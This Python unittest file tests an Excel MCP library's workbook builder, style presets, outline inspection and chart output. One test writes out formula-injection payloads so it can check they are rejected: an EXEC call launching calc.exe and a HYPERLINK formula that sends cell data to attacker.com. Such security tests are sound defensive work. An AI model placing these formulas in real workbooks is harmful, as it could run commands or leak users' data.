"""Tests for single-pass batch workbook building, presets, and outline inspection."""

from __future__ import annotations

import json
import os
import tempfile
from typing import Any, cast
import unittest
from unittest.mock import patch
import zipfile

import openpyxl
from openpyxl.xml.functions import fromstring as xml_fromstring

from excel_mcp.core._io import workbook_session
from excel_mcp.core.builder import SheetSpec, build_single_pass_workbook
from excel_mcp.core.calculations import FormulaSecurityError
from excel_mcp.core.data import batch_write_matrix
from excel_mcp.core.presets import (
    PRESETS,
    apply_data_cell_style,
    apply_header_style,
    auto_fit_column_widths,
    get_preset,
    get_preset_style_bundle,
)
from excel_mcp.core.search import inspect_workbook_outline
from excel_mcp.exceptions.exception_core import SheetNotFoundError, ValidationError
from excel_mcp.tools.batch_tools import (
    build_workbook,
    get_workbook_outline,
)


class TestBatchTools(unittest.TestCase):
    """Test suite for batch builder, presets, and lightweight outline inspection."""

    def setUp(self) -> None:
        self.temp_dir = tempfile.TemporaryDirectory()
        self._env_patch = patch.dict(os.environ, {"EXCEL_MCP_DIRS": self.temp_dir.name})
        self._env_patch.start()

    def tearDown(self) -> None:
        self._env_patch.stop()
        self.temp_dir.cleanup()

    def test_presets_exist(self) -> None:
        """Verify all standard presets exist with required styling attributes."""
        for name in ["corporate", "financial", "modern", "compact"]:
            self.assertIn(name, PRESETS)
            preset = get_preset(name)
            self.assertIn("font_name", preset)
            self.assertIn("header_fill", preset)
            self.assertIn("header_font_color", preset)
            self.assertIn("zebra_fill", preset)
            self.assertIn("currency_format", preset)

    def test_build_single_pass_workbook(self) -> None:
        """Verify single-pass workbook creation with headers, data, zebra styles, and totals."""
        wb_path = os.path.join(self.temp_dir.name, "test_report.xlsx")
        sheets = [
            {
                "name": "Revenue",
                "title": "ANNUAL REVENUE 2026",
                "headers": ["Quarter", "Target", "Actual"],
                "rows": [
                    ["Q1", 100000, 115000],
                    ["Q2", 120000, 128000],
                    ["Q3", 130000, 135000],
                ],
                "currency_columns": [1, 2],
                "auto_totals": [1, 2],
            },
            {
                "name": "Headcount",
                "headers": ["Department", "Employees"],
                "rows": [
                    ["Engineering", 45],
                    ["Sales", 30],
                    ["Marketing", 15],
                ],
                "auto_totals": [1],
            },
        ]

        result = build_single_pass_workbook(
            filename=wb_path,
            sheets=sheets,
            preset="financial",
            auto_fit=True,
        )

        self.assertEqual(result.total_rows_inserted, 6)
        self.assertEqual(len(result.sheets_created), 2)
        self.assertTrue(os.path.exists(wb_path))

        # Inspect generated workbook with openpyxl
        wb = openpyxl.load_workbook(wb_path)
        self.assertIn("Revenue", wb.sheetnames)
        self.assertIn("Headcount", wb.sheetnames)

        rev_ws = wb["Revenue"]
        # Title banner check
        self.assertEqual(rev_ws.cell(row=1, column=1).value, "ANNUAL REVENUE 2026")
        # Check auto totals formula
        # Row 1 is banner, Row 2 is blank, Row 3 is headers, Rows 4,5,6 are data, Row 7 is Total
        total_cell = rev_ws.cell(row=7, column=2)
        self.assertTrue(str(total_cell.value).startswith("=SUM(B4:B6)"))

    def test_inspect_workbook_outline(self) -> None:
        """Verify lightweight outline inspection without loading entire cell matrices."""
        wb_path = os.path.join(self.temp_dir.name, "outline_test.xlsx")
        sheets = [
            {
                "name": "DataSheet",
                "headers": ["ID", "Name", "Score"],
                "rows": [
                    [1, "Alice", 95],
                    [2, "Bob", 88],
                ],
            }
        ]
        build_single_pass_workbook(filename=wb_path, sheets=sheets, preset="modern")

        outline = inspect_workbook_outline(wb_path)
        self.assertEqual(outline.sheet_count, 1)
        self.assertEqual(outline.sheets[0].name, "DataSheet")
        self.assertIn("ID", outline.sheets[0].headers)
        self.assertIn("Score", outline.sheets[0].headers)

    def test_batch_write_matrix(self) -> None:
        """Verify atomic 2D matrix writing."""
        wb_path = os.path.join(self.temp_dir.name, "batch_test.xlsx")
        build_single_pass_workbook(
            filename=wb_path,
            sheets=[{"name": "Grid", "headers": ["A", "B", "C"], "rows": [[1, 2, 3]]}],
        )

        write_res = batch_write_matrix(
            filename=wb_path,
            sheet_name="Grid",
            start_cell="B5",
            data_matrix=[
                ["Data 1", 100],
                ["Data 2", 200],
            ],
        )

        self.assertEqual(write_res.rows_affected, 2)
        self.assertEqual(write_res.columns_affected, 2)
        self.assertEqual(write_res.cells_updated, 4)

        wb = openpyxl.load_workbook(wb_path)
        ws = wb["Grid"]
        self.assertEqual(ws["B5"].value, "Data 1")
        self.assertEqual(ws["C5"].value, 100)
        self.assertEqual(ws["B6"].value, "Data 2")
        self.assertEqual(ws["C6"].value, 200)

    def test_batch_write_invalid_sheet_name_raises(self) -> None:
        """Verify batch_write_matrix raises SheetNotFoundError if sheet does not exist."""
        wb_path = os.path.join(self.temp_dir.name, "missing_sheet.xlsx")
        build_single_pass_workbook(
            filename=wb_path,
            sheets=[{"name": "ValidSheet", "rows": [[1]]}],
        )
        with self.assertRaises(SheetNotFoundError):
            batch_write_matrix(
                filename=wb_path,
                sheet_name="NonExistentSheet",
                start_cell="A1",
                data_matrix=[[10]],
            )

    def test_formula_injection_prevention(self) -> None:
        """Verify dangerous formula patterns are rejected in batch matrix and build."""
        wb_path = os.path.join(self.temp_dir.name, "formula_sec.xlsx")
        build_single_pass_workbook(
            filename=wb_path,
            sheets=[{"name": "SecSheet", "rows": [[1]]}],
        )

        # 1. Reject dangerous functions in batch_write_matrix
        with self.assertRaises(FormulaSecurityError):
            batch_write_matrix(
                filename=wb_path,
                sheet_name="SecSheet",
                start_cell="A1",
                data_matrix=[['=EXEC("calc.exe")']],
            )

        # 2. Reject injection patterns in build_single_pass_workbook
        with self.assertRaises(FormulaSecurityError):
            build_single_pass_workbook(
                filename=os.path.join(self.temp_dir.name, "bad_build.xlsx"),
                sheets=[
                    {
                        "name": "Exploit",
                        "rows": [['=HYPERLINK("http://attacker.com?data=" & A1)']],
                    }
                ],
            )

    def test_outline_header_detection_with_title_banner(self) -> None:
        """Verify outline inspection detects headers on row 3 when row 1 is a title banner."""
        wb_path = os.path.join(self.temp_dir.name, "banner_outline.xlsx")
        build_single_pass_workbook(
            filename=wb_path,
            sheets=[
                {
                    "name": "Report",
                    "title": "EXECUTIVE SUMMARY",
                    "headers": ["Department", "Budget", "Actual"],
                    "rows": [["IT", 50000, 48000]],
                }
            ],
        )

        outline = inspect_workbook_outline(wb_path)
        sheet = outline.sheets[0]
        self.assertEqual(sheet.header_row, 3)
        self.assertEqual(sheet.headers, ["Department", "Budget", "Actual"])

    def test_chart_failure_does_not_corrupt_sheet_cells(self) -> None:
        """Verify chart rendering exceptions produce warnings without polluting sheet cells."""
        wb_path = os.path.join(self.temp_dir.name, "chart_warn.xlsx")
        build_single_pass_workbook(
            filename=wb_path,
            sheets=[
                {
                    "name": "ChartSheet",
                    "headers": ["A", "B"],
                    "rows": [[1, 2]],
                    "chart": {
                        "type": "bar",
                        "data_column": 999,
                    },  # out of bounds column
                }
            ],
        )
        self.assertTrue(os.path.exists(wb_path))
        wb = openpyxl.load_workbook(wb_path)
        ws = wb["ChartSheet"]
        for row in ws.iter_rows(values_only=True):
            for cell_val in row:
                if cell_val is not None:
                    self.assertNotIn("Chart generation error", str(cell_val))
        wb.close()

    def test_tool_wrapper_security(self) -> None:
        """Verify MCP batch tool security rejects forbidden paths."""
        res = build_workbook(
            filename="/etc/forbidden_excel.xlsx",
            sheets=[{"name": "S", "rows": [[1]]}],
        )
        self.assertEqual(res["status"], "error")
        self.assertIn("Access denied", res["message"])
        self.assertEqual(res["error_type"], "PermissionError")

    def test_build_workbook_uniform_font_override_and_navigation(self) -> None:
        """Verify uniform font overrides, <=12pt banners, and freeze/filter settings."""
        target = os.path.join(self.temp_dir.name, "uniform_arial.xlsx")
        res = build_workbook(
            filename=target,
            preset="corporate",
            font_name="Arial",
            font_size=11,
            sheets=[
                {
                    "name": "Ledger",
                    "title": "MONTHLY LEDGER",
                    "headers": ["Item", "Amount"],
                    "rows": [["Hosting", 120.0], ["Domain", 20.0]],
                    "auto_totals": [1],
                    "freeze_panes": "A4",
                    "auto_filter": True,
                }
            ],
        )
        self.assertEqual(res["status"], "success")
        wb = openpyxl.load_workbook(target)
        ws = wb["Ledger"]
        self.assertEqual(ws["A1"].font.name, "Arial")
        self.assertLessEqual(ws["A1"].font.size, 12)
        self.assertEqual(ws["A3"].font.name, "Arial")
        self.assertEqual(ws["A3"].font.size, 11)
        self.assertEqual(ws["A4"].font.name, "Arial")
        self.assertEqual(ws["A4"].font.size, 11)
        self.assertEqual(ws["B6"].font.name, "Arial")
        self.assertEqual(ws["B6"].font.size, 11)
        self.assertEqual(ws.freeze_panes, "A4")
        self.assertEqual(ws.auto_filter.ref, "A3:B5")
        wb.close()

    def test_build_workbook_dynamic_totals_validations_and_multi_charts(self) -> None:
        """Verify per-column auto_totals aggregations, inline data_validations, and charts list."""
        target = os.path.join(self.temp_dir.name, "dynamic_report.xlsx")
        res = build_workbook(
            filename=target,
            sheets=[
                {
                    "name": "KPI",
                    "headers": ["Status", "Revenue", "Margin", "Items", "Sub"],
                    "rows": [
                        ["Open", 1000.0, 0.25, 2, 500.0],
                        ["Closed", 2000.0, 0.35, 4, 700.0],
                    ],
                    "auto_totals": {
                        "Revenue": "SUM",
                        "Margin": "AVERAGE",
                        "Items": "MAX",
                        "Sub": "SUBTOTAL",
                    },
                    "data_validations": [
                        {
                            "range": "A2:A3",
                            "type": "list",
                            "formula1": '"Open,Closed"',
                        }
                    ],
                    "charts": [
                        {
                            "type": "bar",
                            "title": "Revenue",
                            "data_column": 2,
                            "label_column": 1,
                        },
                        {
                            "type": "line",
                            "title": "Margin",
                            "data_column": 3,
                            "label_column": 1,
                            "position": "G2",
                        },
                    ],
                }
            ],
        )
        self.assertEqual(res["status"], "success")
        self.assertEqual(res["data"]["charts_created"], 2)

        wb = openpyxl.load_workbook(target)
        ws = wb["KPI"]
        self.assertEqual(ws["B4"].value, "=SUM(B2:B3)")
        self.assertEqual(ws["C4"].value, "=AVERAGE(C2:C3)")
        self.assertEqual(ws["D4"].value, "=MAX(D2:D3)")
        self.assertEqual(ws["E4"].value, "=SUBTOTAL(9,E2:E3)")
        self.assertEqual(len(ws.data_validations.dataValidation), 1)
        self.assertEqual(
            ws.data_validations.dataValidation[0].formula1, '"Open,Closed"'
        )
        self.assertEqual(len(ws._charts), 2)
        wb.close()

    def test_build_workbook_zero_validation_json_totals_and_failed_chart_count(
        self,
    ) -> None:
        """Verify formula1=0 validation, stringified JSON auto_totals keys, and chart count."""
        target = os.path.join(self.temp_dir.name, "edge_cases.xlsx")
        res = build_workbook(
            filename=target,
            sheets=[
                {
                    "name": "Edges",
                    "headers": ["Item", "Qty", "Price"],
                    "rows": [["Pen", 0, 2.5], ["Book", 5, 10.0]],
                    "auto_totals": {"1": "SUM", "Price": "AVERAGE"},
                    "data_validations": [
                        {
                            "range": "B2:B3",
                            "validation_type": "whole",
                            "operator": "greaterThanOrEqual",
                            "formula1": 0,
                        }
                    ],
                    "charts": {
                        "type": "bar",
                        "title": "Bad",
                        "data_column": 999,
                    },
                }
            ],
        )
        self.assertEqual(res["status"], "success")
        self.assertEqual(res["data"]["charts_created"], 0)
        self.assertTrue(res["data"]["warnings"])

        wb = openpyxl.load_workbook(target)
        ws = wb["Edges"]
        self.assertEqual(ws["B4"].value, "=SUM(B2:B3)")
        self.assertEqual(ws["C4"].value, "=AVERAGE(C2:C3)")
        self.assertEqual(len(ws.data_validations.dataValidation), 1)
        self.assertEqual(ws.data_validations.dataValidation[0].formula1, "0")
        wb.close()

    def test_build_workbook_validates_sheet_specs_and_names(self) -> None:
        """Verify SheetSpec validation, sheet name rules, and duplicate sheet rejection."""
        with self.assertRaises(Exception):
            SheetSpec.model_validate({"name": "Bad", "rows": "not-a-list"})

        target = os.path.join(self.temp_dir.name, "invalid_spec.xlsx")
        with self.assertRaises(ValidationError):
            build_single_pass_workbook(
                filename=target,
                sheets=cast(Any, [{"name": "Bad", "rows": "not-a-list"}]),
            )

        with self.assertRaises(ValidationError):
            build_single_pass_workbook(
                filename=target,
                sheets=[{"name": "Invalid/Name", "rows": [[1]]}],
            )

        with self.assertRaises(ValidationError):
            build_single_pass_workbook(
                filename=target,
                sheets=[
                    {"name": "Summary", "rows": [[1]]},
                    {"name": "summary", "rows": [[2]]},
                ],
            )

    def test_auto_totals_true_skips_text_and_bool_columns(self) -> None:
        """Verify auto_totals=True only sums numeric, currency, or explicitly numeric columns."""
        target = os.path.join(self.temp_dir.name, "auto_totals_numeric_only.xlsx")
        build_single_pass_workbook(
            filename=target,
            sheets=[
                {
                    "name": "Mixed",
                    "headers": [
                        "Item",
                        "Status",
                        "Active",
                        "Qty",
                        "Amount",
                        "EmptyCurr",
                        "EmptyNum",
                    ],
                    "rows": [
                        ["Alpha", "Open", True, 10, 25.5, None, None],
                        ["Beta", "Closed", False, 20, 30.0, None, None],
                    ],
                    "currency_columns": ["EmptyCurr"],
                    "numeric_columns": ["EmptyNum"],
                    "auto_totals": True,
                }
            ],
        )

        wb = openpyxl.load_workbook(target)
        ws = wb["Mixed"]
        self.assertEqual(ws["A4"].value, "Total")
        self.assertIsNone(ws["B4"].value)
        self.assertIsNone(ws["C4"].value)
        self.assertEqual(ws["D4"].value, "=SUM(D2:D3)")
        self.assertEqual(ws["E4"].value, "=SUM(E2:E3)")
        self.assertEqual(ws["F4"].value, "=SUM(F2:F3)")
        self.assertEqual(ws["G4"].value, "=SUM(G2:G3)")
        self.assertEqual(ws["B4"].number_format, "General")
        self.assertEqual(ws["C4"].number_format, "General")
        self.assertEqual(ws["F4"].number_format, "$#,##0.00")
        self.assertEqual(ws["G4"].number_format, "#,##0.00")
        wb.close()

    def test_auto_fit_ignores_merged_title_banner_but_keeps_vertical_merge(
        self,
    ) -> None:
        """Verify wide merged title banners do not stretch Column A, while vertical merges still count."""
        target = os.path.join(self.temp_dir.name, "wide_banner.xlsx")
        build_single_pass_workbook(
            filename=target,
            sheets=[
                {
                    "name": "Banner",
                    "title": (
                        "EXECUTIVE ANNUAL CONSOLIDATED FINANCIAL PERFORMANCE "
                        "DASHBOARD REPORT 2026"
                    ),
                    "headers": ["ID", "Category", "Value"],
                    "rows": [
                        ["A1", "Ops", 100],
                        ["A2", "Sales", 200],
                    ],
                }
            ],
            auto_fit=True,
        )

        wb = openpyxl.load_workbook(target)
        ws = wb["Banner"]
        self.assertEqual(ws.column_dimensions["A"].width, 12)
        wb.close()

        vertical_wb = openpyxl.Workbook()
        vertical_ws = vertical_wb.active
        assert vertical_ws is not None
        vertical_ws["A1"] = "Cat"
        vertical_ws["B1"] = "Val"
        vertical_ws.merge_cells("A2:A4")
        vertical_ws["A2"] = "Vertical Merged Category"
        vertical_ws["B2"] = 10
        auto_fit_column_widths(vertical_ws)
        self.assertEqual(
            vertical_ws.column_dimensions["A"].width,
            len("Vertical Merged Category") + 4,
        )
        vertical_wb.close()

    def test_builder_cartesian_and_scatter_charts_emit_valid_ooxml(self) -> None:
        """Verify builder bar, line, area, and scatter charts emit valid OOXML axes and scatter settings."""
        chart_ns = {"c": "http://schemas.openxmlformats.org/drawingml/2006/chart"}

        for ctype in ("bar", "line", "area", "scatter"):
            target = os.path.join(self.temp_dir.name, f"builder_{ctype}.xlsx")
            result = build_single_pass_workbook(
                filename=target,
                sheets=[
                    {
                        "name": "Metrics",
                        "headers": ["X", "Value"],
                        "rows": [[1, 10], [2, 20], [3, 15]],
                        "chart": {
                            "type": ctype,
                            "title": f"{ctype.title()} Chart",
                            "data_column": 2,
                            "label_column": 1,
                        },
                    }
                ],
            )
            self.assertEqual(result.charts_created, 1)
            self.assertEqual(result.warnings, [])

            with zipfile.ZipFile(target) as zf:
                root = xml_fromstring(zf.read("xl/charts/chart1.xml"))

            plot_area = root.find(".//c:plotArea", chart_ns)
            self.assertIsNotNone(plot_area)
            assert plot_area is not None

            axes = [
                child
                for child in plot_area
                if child.tag.endswith(("catAx", "valAx", "dateAx", "serAx"))
            ]
            self.assertEqual(len(axes), 2)
            ax_positions = []
            for axis in axes:
                ax_pos = axis.find("./c:axPos", chart_ns)
                delete_el = axis.find("./c:delete", chart_ns)
                tick_lbl = axis.find("./c:tickLblPos", chart_ns)
                self.assertIsNotNone(ax_pos)
                self.assertIsNotNone(delete_el)
                self.assertIsNotNone(tick_lbl)
                assert ax_pos is not None
                assert delete_el is not None
                assert tick_lbl is not None
                self.assertEqual(delete_el.attrib.get("val"), "0")
                self.assertEqual(tick_lbl.attrib.get("val"), "nextTo")
                ax_positions.append(ax_pos.attrib.get("val"))
            self.assertEqual(ax_positions, ["b", "l"])

            if ctype == "scatter":
                scatter_style = root.find(".//c:scatterChart/c:scatterStyle", chart_ns)
                self.assertIsNotNone(scatter_style)
                assert scatter_style is not None
                self.assertEqual(scatter_style.attrib.get("val"), "marker")

                ser = root.find(".//c:scatterChart/c:ser", chart_ns)
                self.assertIsNotNone(ser)
                assert ser is not None
                tx_formula = ser.find("./c:tx/c:strRef/c:f", chart_ns)
                self.assertIsNotNone(tx_formula)
                assert tx_formula is not None
                self.assertTrue(str(tx_formula.text).endswith("B1"))
                marker_symbol = ser.find("./c:marker/c:symbol", chart_ns)
                self.assertIsNotNone(marker_symbol)
                assert marker_symbol is not None
                self.assertNotIn(marker_symbol.attrib.get("val"), (None, "", "none"))

    def test_builder_pie_chart_empty_title_and_style_id(self) -> None:
        """Verify builder pie chart skips Cartesian axes, omits empty titles, and applies style_id."""
        chart_ns = {"c": "http://schemas.openxmlformats.org/drawingml/2006/chart"}
        target = os.path.join(self.temp_dir.name, "builder_pie.xlsx")
        result = build_single_pass_workbook(
            filename=target,
            sheets=[
                {
                    "name": "Share",
                    "headers": ["Segment", "Amount"],
                    "rows": [["A", 40], ["B", 60]],
                    "chart": {
                        "type": "pie",
                        "title": "",
                        "style_id": 15,
                        "data_column": 2,
                        "label_column": 1,
                    },
                }
            ],
        )
        self.assertEqual(result.charts_created, 1)

        with zipfile.ZipFile(target) as zf:
            root = xml_fromstring(zf.read("xl/charts/chart1.xml"))
        style_el = root.find("./c:style", chart_ns)
        self.assertIsNotNone(style_el)
        assert style_el is not None
        self.assertEqual(style_el.attrib.get("val"), "15")
        self.assertIsNotNone(root.find(".//c:pieChart", chart_ns))
        self.assertEqual(root.findall(".//c:axPos", chart_ns), [])
        self.assertEqual(root.findall(".//c:title", chart_ns), [])

    def test_outline_scoring_skips_metadata_rows_and_detects_real_headers(self) -> None:
        """Verify metadata in A1:B1 does not trigger early stop before 8 headers on row 3."""
        wb_path = os.path.join(self.temp_dir.name, "metadata_outline.xlsx")
        wb = openpyxl.Workbook()
        ws = wb.active
        assert ws is not None
        ws.title = "Quarterly"
        ws["A1"] = "Report:"
        ws["B1"] = "Q4 2026"
        expected_headers = [
            "ID",
            "Account",
            "Region",
            "Q1",
            "Q2",
            "Q3",
            "Q4",
            "Total",
        ]
        for col_idx, header in enumerate(expected_headers, start=1):
            ws.cell(row=3, column=col_idx, value=header)
        ws.append([101, "Acme", "North", 10, 20, 30, 40, "=SUM(D4:G4)"])
        wb.save(wb_path)
        wb.close()

        outline = inspect_workbook_outline(wb_path)
        sheet = outline.sheets[0]
        self.assertEqual(sheet.header_row, 3)
        self.assertEqual(sheet.headers, expected_headers)
        self.assertEqual(sheet.header_columns, {})
        self.assertTrue(sheet.has_formulas)
        self.assertEqual(sheet.formula_count, 1)

    def test_outline_sparse_and_offset_header_columns(self) -> None:
        """Verify sparse headers (A1, C1, E1) and offset headers populate header_columns, while contiguous A1 omits it."""
        wb_path = os.path.join(self.temp_dir.name, "sparse_outline.xlsx")
        wb = openpyxl.Workbook()
        ws_sparse = wb.active
        assert ws_sparse is not None
        ws_sparse.title = "Sparse"
        ws_sparse["A1"] = "ID"
        ws_sparse["C1"] = "Revenue"
        ws_sparse["E1"] = "Status"
        ws_sparse["A2"] = 1
        ws_sparse["C2"] = 500
        ws_sparse["E2"] = "Active"

        ws_offset = wb.create_sheet("Offset")
        ws_offset["B2"] = "Code"
        ws_offset["C2"] = "Amount"
        ws_offset["B3"] = "X1"
        ws_offset["C3"] = 99

        ws_contig = wb.create_sheet("Contiguous")
        ws_contig.append(["ID", "Name", "Score"])
        ws_contig.append([1, "Alice", 95])

        wb.save(wb_path)
        wb.close()

        outline = inspect_workbook_outline(wb_path)
        by_name = {s.name: s for s in outline.sheets}

        self.assertEqual(by_name["Sparse"].headers, ["ID", "Revenue", "Status"])
        self.assertEqual(
            by_name["Sparse"].header_columns,
            {"A": "ID", "C": "Revenue", "E": "Status"},
        )
        self.assertEqual(by_name["Offset"].header_row, 2)
        self.assertEqual(by_name["Offset"].header_columns, {"B": "Code", "C": "Amount"})
        self.assertEqual(by_name["Contiguous"].header_columns, {})

        res = get_workbook_outline(filename=wb_path)
        self.assertEqual(res["status"], "success")
        serialized_by_name = {s["name"]: s for s in res["data"]["sheets"]}
        self.assertEqual(
            serialized_by_name["Sparse"]["header_columns"],
            {"A": "ID", "C": "Revenue", "E": "Status"},
        )
        self.assertNotIn("header_columns", serialized_by_name["Contiguous"])

    def test_outline_tie_breaks_toward_earlier_row(self) -> None:
        """Verify equal header scores select the earlier row."""
        wb_path = os.path.join(self.temp_dir.name, "tie_break.xlsx")
        wb = openpyxl.Workbook()
        ws = wb.active
        assert ws is not None
        ws.title = "TextTable"
        ws.append(["First", "Second", "Third"])
        ws.append(["Alpha", "Beta", "Gamma"])
        wb.save(wb_path)
        wb.close()

        outline = inspect_workbook_outline(wb_path)
        self.assertEqual(outline.sheets[0].header_row, 1)
        self.assertEqual(outline.sheets[0].headers, ["First", "Second", "Third"])

    def test_outline_sheet_name_filtering_and_missing_sheet_error(self) -> None:
        """Verify sheet_name inspects only the requested sheet and returns SheetNotFoundError if missing."""
        wb_path = os.path.join(self.temp_dir.name, "filter_sheets.xlsx")
        build_single_pass_workbook(
            filename=wb_path,
            sheets=[
                {
                    "name": "Summary",
                    "headers": ["Metric", "Value"],
                    "rows": [["Rev", 10]],
                },
                {"name": "Detail", "headers": ["ID", "Item"], "rows": [[1, "Widget"]]},
            ],
        )

        res = get_workbook_outline(filename=wb_path, sheet_name="Summary")
        self.assertEqual(res["status"], "success")
        self.assertEqual(res["data"]["sheet_count"], 2)
        self.assertEqual(len(res["data"]["sheets"]), 1)
        self.assertEqual(res["data"]["sheets"][0]["name"], "Summary")
        self.assertNotIn("truncated", res["data"])

        err = get_workbook_outline(filename=wb_path, sheet_name="MissingSheet")
        self.assertEqual(err["status"], "error")
        self.assertEqual(err["error_type"], "SheetNotFoundError")

        with self.assertRaises(SheetNotFoundError):
            inspect_workbook_outline(wb_path, sheet_name="MissingSheet")

    def test_outline_pagination_and_validation_errors(self) -> None:
        """Verify offset/limit pagination, truncated flag, and ValidationError on invalid bounds."""
        wb_path = os.path.join(self.temp_dir.name, "paginated.xlsx")
        build_single_pass_workbook(
            filename=wb_path,
            sheets=[
                {"name": f"Sheet{i}", "headers": ["A", "B"], "rows": [[i, i * 2]]}
                for i in range(1, 6)
            ],
        )

        page1 = get_workbook_outline(filename=wb_path, offset=0, limit=2)
        self.assertEqual(page1["status"], "success")
        self.assertEqual(page1["data"]["sheet_count"], 5)
        self.assertEqual(
            [s["name"] for s in page1["data"]["sheets"]], ["Sheet1", "Sheet2"]
        )
        self.assertTrue(page1["data"]["truncated"])

        page2 = get_workbook_outline(filename=wb_path, offset=2, limit=2)
        self.assertEqual(page2["status"], "success")
        self.assertEqual(
            [s["name"] for s in page2["data"]["sheets"]], ["Sheet3", "Sheet4"]
        )
        self.assertTrue(page2["data"]["truncated"])

        last_page = get_workbook_outline(filename=wb_path, offset=4, limit=2)
        self.assertEqual(last_page["status"], "success")
        self.assertEqual([s["name"] for s in last_page["data"]["sheets"]], ["Sheet5"])
        self.assertNotIn("truncated", last_page["data"])

        neg_offset = get_workbook_outline(filename=wb_path, offset=-1)
        self.assertEqual(neg_offset["status"], "error")
        self.assertEqual(neg_offset["error_type"], "ValidationError")

        bad_limit = get_workbook_outline(filename=wb_path, limit=0)
        self.assertEqual(bad_limit["status"], "error")
        self.assertEqual(bad_limit["error_type"], "ValidationError")

        empty_name = get_workbook_outline(filename=wb_path, sheet_name="")
        self.assertEqual(empty_name["status"], "error")
        self.assertEqual(empty_name["error_type"], "ValidationError")

    def test_outline_compact_serialization_20_sheets_size_reduction(self) -> None:
        """Verify 20-sheet formula-free workbook omits default fields and reduces JSON size by >=35%."""
        wb_path = os.path.join(self.temp_dir.name, "twenty_sheets.xlsx")
        wb = openpyxl.Workbook()
        first = wb.active
        assert first is not None
        first.title = "Sheet1"
        first.append(["ID", "Name", "Amount"])
        first.append([1, "Row1", 100])
        for i in range(2, 21):
            ws = wb.create_sheet(f"Sheet{i}")
            ws.append(["ID", "Name", "Amount"])
            ws.append([i, f"Row{i}", i * 100])
        wb.save(wb_path)
        wb.close()

        outline = inspect_workbook_outline(wb_path)
        full_json = json.dumps(outline.model_dump())

        res = get_workbook_outline(filename=wb_path)
        self.assertEqual(res["status"], "success")
        compact_json = json.dumps(res["data"])

        for sheet in res["data"]["sheets"]:
            self.assertNotIn("has_formulas", sheet)
            self.assertNotIn("formula_count", sheet)
            self.assertNotIn("warnings", sheet)
            self.assertNotIn("header_columns", sheet)

        reduction = (len(full_json) - len(compact_json)) / len(full_json)
        self.assertGreaterEqual(reduction, 0.35)

    def test_preset_style_bundle_caching_and_helpers(self) -> None:
        """Verify preset style bundles are cached and applied identically."""
        b1 = get_preset_style_bundle("corporate", font_name="Arial", font_size=10)
        b2 = get_preset_style_bundle("CORPORATE ", font_name="Arial", font_size=10)
        b3 = get_preset_style_bundle("financial", font_name="Arial", font_size=10)
        self.assertIs(b1, b2)
        self.assertIsNot(b1, b3)

        wb = openpyxl.Workbook()
        try:
            ws = wb.active
            assert ws is not None
            apply_header_style(
                ws["A1"], preset_name="corporate", font_name="Arial", font_size=10
            )
            apply_data_cell_style(
                ws["A2"],
                row_idx=2,
                preset_name="corporate",
                is_currency=True,
                font_name="Arial",
                font_size=10,
            )
            self.assertEqual(ws["A1"].font.name, "Arial")
            self.assertEqual(ws["A1"].font.size, 10)
            self.assertTrue(ws["A1"].font.bold)
            self.assertEqual(ws["A2"].number_format, "$#,##0.00")
            self.assertEqual(ws["A2"].fill.fill_type, "solid")
        finally:
            wb.close()

    def test_write_only_and_standard_mode_parity(self) -> None:
        """Verify write-only and standard builds produce identical cell values, styles, and dimensions."""
        shared_sheet: dict[str, Any] = {
            "name": "Metrics",
            "headers": ["Region", "Revenue", "Units", "Notes"],
            "rows": [
                ["North", 12500.5, 10, "Line1\nLonger second line"],
                ["South", 24000.0, 20, "=B2+B3"],
                ["West", 8500.25, 5, None],
            ],
            "currency_columns": ["Revenue"],
            "numeric_columns": ["Units"],
            "auto_totals": {"Revenue": "SUM", "Units": "AVERAGE"},
            "freeze_panes": "A2",
            "auto_filter": True,
        }

        wo_path = os.path.join(self.temp_dir.name, "parity_wo.xlsx")
        std_path = os.path.join(self.temp_dir.name, "parity_std.xlsx")

        with patch(
            "excel_mcp.core.builder.workbook_session", wraps=workbook_session
        ) as spy_session:
            build_single_pass_workbook(
                filename=wo_path,
                sheets=[shared_sheet],
                preset="financial",
                auto_fit=True,
                font_name="Arial",
                font_size=10,
            )
            self.assertTrue(spy_session.call_args.kwargs.get("write_only"))

        with patch(
            "excel_mcp.core.builder.workbook_session", wraps=workbook_session
        ) as spy_session:
            build_single_pass_workbook(
                filename=std_path,
                sheets=[
                    shared_sheet,
                    {
                        "name": "ValidatedSheet",
                        "headers": ["Status"],
                        "rows": [["Open"]],
                        "data_validations": [
                            {
                                "range": "A2:A2",
                                "type": "list",
                                "formula1": '"Open,Closed"',
                            }
                        ],
                    },
                ],
                preset="financial",
                auto_fit=True,
                font_name="Arial",
                font_size=10,
            )
            self.assertFalse(spy_session.call_args.kwargs.get("write_only"))

        wb_wo = openpyxl.load_workbook(wo_path)
        wb_std = openpyxl.load_workbook(std_path)
        try:
            ws_wo = wb_wo["Metrics"]
            ws_std = wb_std["Metrics"]
            self.assertEqual(ws_wo.max_row, ws_std.max_row)
            self.assertEqual(ws_wo.max_column, ws_std.max_column)
            self.assertEqual(ws_wo.freeze_panes, ws_std.freeze_panes)
            self.assertEqual(ws_wo.auto_filter.ref, ws_std.auto_filter.ref)

            for r in range(1, ws_std.max_row + 1):
                self.assertEqual(
                    ws_wo.row_dimensions[r].height, ws_std.row_dimensions[r].height
                )
                for c in range(1, ws_std.max_column + 1):
                    c_wo = ws_wo.cell(row=r, column=c)
                    c_std = ws_std.cell(row=r, column=c)
                    self.assertEqual(c_wo.value, c_std.value)
                    self.assertEqual(c_wo.font.name, c_std.font.name)
                    self.assertEqual(c_wo.font.size, c_std.font.size)
                    self.assertEqual(c_wo.font.bold, c_std.font.bold)
                    self.assertEqual(c_wo.font.color.rgb, c_std.font.color.rgb)
                    self.assertEqual(c_wo.fill.fill_type, c_std.fill.fill_type)
                    self.assertEqual(
                        c_wo.fill.start_color.rgb, c_std.fill.start_color.rgb
                    )
                    self.assertEqual(c_wo.border.left.style, c_std.border.left.style)
                    self.assertEqual(
                        c_wo.border.bottom.style, c_std.border.bottom.style
                    )
                    self.assertEqual(
                        c_wo.alignment.horizontal, c_std.alignment.horizontal
                    )
                    self.assertEqual(c_wo.alignment.vertical, c_std.alignment.vertical)
                    self.assertEqual(
                        c_wo.alignment.wrap_text, c_std.alignment.wrap_text
                    )
                    self.assertEqual(c_wo.number_format, c_std.number_format)

            for col_letter in ["A", "B", "C", "D"]:
                self.assertEqual(
                    ws_wo.column_dimensions[col_letter].width,
                    ws_std.column_dimensions[col_letter].width,
                )
        finally:
            wb_wo.close()
            wb_std.close()

    def test_write_only_charts_autofilter_and_fallback_eligibility(self) -> None:
        """Verify write-only supports charts/auto_filter and falls back for title/data_validations."""
